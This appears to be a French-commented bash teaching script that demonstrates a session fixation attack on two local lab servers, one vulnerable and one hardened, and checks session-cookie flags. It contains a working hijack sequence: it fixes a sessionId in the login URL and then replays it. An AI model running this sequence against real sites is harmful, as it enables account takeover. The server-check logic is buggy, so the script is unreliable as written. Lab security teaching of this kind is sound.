#!/bin/bash

# Session Fixation Attack Testing Script
# Script simple pour tester l'attaque de session fixation

# Couleurs
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color
BOLD='\033[1m'

# Configuration
VULNERABLE_SERVER="http://localhost:5001"
SECURE_SERVER="http://localhost:5000"
TEST_USER="testuser"
TEST_PASS="password123"

# ==================== Functions ====================

print_header() {
    echo -e "\n${BOLD}${CYAN}========================================${NC}"
    echo -e "${BOLD}${CYAN}$1${NC}"
    echo -e "${BOLD}${CYAN}========================================${NC}\n"
}

print_success() {
    echo -e "${GREEN}✓ $1${NC}"
}

print_error() {
    echo -e "${RED}✗ $1${NC}"
}

print_info() {
    echo -e "${BLUE}ℹ $1${NC}"
}

print_warning() {
    echo -e "${YELLOW}⚠ $1${NC}"
}

# Vérifier si un serveur est accessible
check_server() {
    local url=$1
    local name=$2
    
    if curl -s "${url}/api/health" > /dev/null 2>&1; then
        print_success "${name} accessible: ${url}"
        return 0
    else
        print_error "${name} INACCESSIBLE: ${url}"
        return 1
    fi
}

# Test basique: Créer un sessionId et tenter le hijack
test_basic_fixation() {
    local server=$1
    local server_name=$2
    
    print_header "${server_name}: Test Basique de Session Fixation"
    
    # Générer un sessionId unique
    local session_id="attack_$(date +%s%N | cut -b1-13)"
    
    print_info "Étape 1: Attaquant crée sessionId"
    echo -e "${CYAN}Session ID: ${BOLD}${session_id}${NC}"
    echo ""
    
    print_info "Étape 2: Créer lien malveillant"
    local attack_url="${server}/api/auth/login?sessionId=${session_id}"
    echo -e "${CYAN}URL: ${attack_url}${NC}"
    echo ""
    
    print_info "Étape 3: Victime se connecte via ce lien"
    
    # Sauvegarder les cookies
    local cookies_file="/tmp/cookies_${server_name}_$$.txt"
    
    local response=$(curl -s -X POST "${attack_url}" \
        -H "Content-Type: application/json" \
        -d "{\"username\":\"${TEST_USER}\",\"password\":\"${TEST_PASS}\"}" \
        -c "${cookies_file}" \
        -w "%{http_code}")
    
    local status_code=$(echo "$response" | tail -c 4)
    
    if [ "$status_code" = "200" ]; then
        print_success "Connexion réussie (HTTP $status_code)"
        echo ""
        
        print_info "Cookies reçus:"
        cat "${cookies_file}" | grep sessionId
        echo ""
        
        print_info "Étape 4: Attaquant essaie de hijacker"
        
        # Tester l'accès avec le sessionId
        local hijack=$(curl -s "${server}/api/auth/me" \
            -H "Cookie: sessionId=${session_id}" \
            -w "%{http_code}")
        
        local hijack_status=$(echo "$hijack" | tail -c 4)
        local hijack_body=$(echo "$hijack" | head -c -4)
        
        if [ "$hijack_status" = "200" ]; then
            print_error "ATTAQUE RÉUSSIE! Status: $hijack_status"
            echo -e "${RED}Données obtenues:${NC}"
            echo "$hijack_body" | grep -o '"username":"[^"]*"'
            echo ""
            return 1  # Attaque réussie = vulnérable
        else
            print_success "Accès refusé (HTTP $hijack_status)"
            print_success "ATTAQUE BLOQUÉE!"
            echo ""
            return 0  # Attaque bloquée = sécurisé
        fi
    else
        print_error "Erreur de connexion: HTTP $status_code"
        return 2
    fi
    
    rm -f "${cookies_file}"
}

# Test avancé: Vérifier la régénération du sessionId
test_session_regeneration() {
    local server=$1
    local server_name=$2
    
    print_header "${server_name}: Test de Régénération"
    
    print_info "Connexion et vérification du sessionId..."
    
    # Se connecter et capturer tous les cookies
    local response=$(curl -s -X POST "${server}/api/auth/login" \
        -H "Content-Type: application/json" \
        -d "{\"username\":\"${TEST_USER}\",\"password\":\"${TEST_PASS}\"}" \
        -i)
    
    # Extraire le Set-Cookie pour sessionId
    local session_cookies=$(echo "$response" | grep -i "set-cookie.*sessionId")
    
    if [ -z "$session_cookies" ]; then
        print_warning "Aucun cookie sessionId trouvé"
        return
    fi
    
    echo -e "${CYAN}Cookies reçus:${NC}"
    echo "$session_cookies" | sed 's/^/  /'
    echo ""
    
    # Analyser les flags
    if echo "$session_cookies" | grep -qi "HttpOnly"; then
        print_success "HttpOnly flag présent (sécurisé)"
    else
        print_error "HttpOnly flag absent (vulnérable)"
    fi
    
    if echo "$session_cookies" | grep -qi "Secure"; then
        print_success "Secure flag présent (sécurisé)"
    else
        print_warning "Secure flag absent"
    fi
    
    if echo "$session_cookies" | grep -qi "SameSite"; then
        print_success "SameSite flag présent (sécurisé)"
    else
        print_warning "SameSite flag absent"
    fi
}

# Comparer les deux serveurs
compare_servers() {
    print_header "COMPARAISON: Vulnérable vs Sécurisé"
    
    echo "Fonctionnalité de Sécurité                   Vulnérable    Sécurisé"
    echo "─────────────────────────────────────────────────────────────────"
    echo "SessionId généré côté serveur               ✗             ✓"
    echo "SessionId régénéré après login              ✗             ✓"
    echo "Cookie HttpOnly                             ✗             ✓"
    echo "Cookie Secure                               ✗             ✓"
    echo "SameSite flag                               ✗             ✓"
    echo "CSRF token                                  ✗             ✓"
    echo "Session binding (IP + User-Agent)           ✗             ✓"
    echo "Vulnérable à Session Fixation               ✓             ✗"
    echo ""
}

# Menu interactif
show_menu() {
    echo -e "\n${BOLD}Menu Principal:${NC}"
    echo "1) Tester l'attaque sur version vulnérable"
    echo "2) Tester l'attaque sur version sécurisée"
    echo "3) Tester la régénération (vulnérable)"
    echo "4) Tester la régénération (sécurisée)"
    echo "5) Lancer tous les tests"
    echo "6) Comparer les deux serveurs"
    echo "7) Tester la génération du sessionId"
    echo "0) Quitter"
    echo ""
    read -p "Choisissez une option: " choice
}

# Test: Vérifier comment le sessionId est généré
test_sessionid_generation() {
    print_header "Test: Génération du SessionId"
    
    local server=$1
    local server_name=$2
    
    print_info "Appel 1: Créer une session"
    local sessionid_1=$(curl -s -X POST "${server}/api/auth/login" \
        -H "Content-Type: application/json" \
        -d "{\"username\":\"${TEST_USER}\",\"password\":\"${TEST_PASS}\"}" \
        -i | grep -i "set-cookie.*sessionId" | head -1 | sed 's/.*sessionId=//' | sed 's/[;].*//')
    
    echo -e "SessionId 1: ${CYAN}${sessionid_1}${NC}"
    
    sleep 1
    
    print_info "Appel 2: Créer une autre session"
    local sessionid_2=$(curl -s -X POST "${server}/api/auth/login" \
        -H "Content-Type: application/json" \
        -d "{\"username\":\"${TEST_USER}\",\"password\":\"${TEST_PASS}\"}" \
        -i | grep -i "set-cookie.*sessionId" | head -1 | sed 's/.*sessionId=//' | sed 's/[;].*//')
    
    echo -e "SessionId 2: ${CYAN}${sessionid_2}${NC}"
    
    echo ""
    
    if [ "$sessionid_1" = "$sessionid_2" ]; then
        print_error "SessionIds identiques (vulnérable - pas d'aléatoire!)"
    else
        print_success "SessionIds différents (bonne génération)"
    fi
}

# Menu principal
main_menu() {
    while true; do
        show_menu
        
        case $choice in
            1)
                test_basic_fixation "$VULNERABLE_SERVER" "VULNÉRABLE (Port 5001)"
                ;;
            2)
                test_basic_fixation "$SECURE_SERVER" "SÉCURISÉ (Port 5000)"
                ;;
            3)
                test_session_regeneration "$VULNERABLE_SERVER" "VULNÉRABLE"
                ;;
            4)
                test_session_regeneration "$SECURE_SERVER" "SÉCURISÉ"
                ;;
            5)
                print_info "Lancement de tous les tests..."
                test_basic_fixation "$VULNERABLE_SERVER" "VULNÉRABLE (Port 5001)"
                sleep 1
                test_basic_fixation "$SECURE_SERVER" "SÉCURISÉ (Port 5000)"
                sleep 1
                test_session_regeneration "$VULNERABLE_SERVER" "VULNÉRABLE"
                sleep 1
                test_session_regeneration "$SECURE_SERVER" "SÉCURISÉ"
                sleep 1
                compare_servers
                ;;
            6)
                compare_servers
                ;;
            7)
                test_sessionid_generation "$VULNERABLE_SERVER" "VULNÉRABLE"
                echo ""
                test_sessionid_generation "$SECURE_SERVER" "SÉCURISÉ"
                ;;
            0)
                print_info "Quitter"
                exit 0
                ;;
            *)
                print_error "Option invalide!"
                ;;
        esac
    done
}

# ==================== MAIN ====================

# Banneau
echo -e "\n${BOLD}${CYAN}"
cat << "EOF"
╔════════════════════════════════════════════════════════════╗
║                                                            ║
║         SESSION FIXATION - OUTIL DE TEST BASH             ║
║         Test de Sécurité Pédagogique                      ║
║                                                            ║
╚════════════════════════════════════════════════════════════╝
EOF
echo -e "${NC}"

# Vérifier les serveurs
print_info "Vérification de la connexion aux serveurs...\n"

vuln_ok=$(check_server "$VULNERABLE_SERVER" "Vulnérable")
secure_ok=$(check_server "$SECURE_SERVER" "Sécurisé")

if [ $vuln_ok -ne 0 ] && [ $secure_ok -ne 0 ]; then
    print_error "Aucun serveur accessible!"
    print_info "Lancez 'docker compose up -d' avant de continuer"
    exit 1
fi

echo ""

# Vérifier les arguments de la ligne de commande
if [ $# -eq 0 ]; then
    # Mode interactif
    main_menu
else
    # Mode script
    case $1 in
        --vulnerable)
            test_basic_fixation "$VULNERABLE_SERVER" "VULNÉRABLE (Port 5001)"
            ;;
        --secure)
            test_basic_fixation "$SECURE_SERVER" "SÉCURISÉ (Port 5000)"
            ;;
        --all)
            test_basic_fixation "$VULNERABLE_SERVER" "VULNÉRABLE (Port 5001)"
            sleep 1
            test_basic_fixation "$SECURE_SERVER" "SÉCURISÉ (Port 5000)"
            sleep 1
            compare_servers
            ;;
        --regeneration)
            test_session_regeneration "$VULNERABLE_SERVER" "VULNÉRABLE"
            echo ""
            test_session_regeneration "$SECURE_SERVER" "SÉCURISÉ"
            ;;
        --compare)
            compare_servers
            ;;
        *)
            echo "Usage: $0 [--vulnerable|--secure|--all|--regeneration|--compare]"
            exit 1
            ;;
    esac
fi
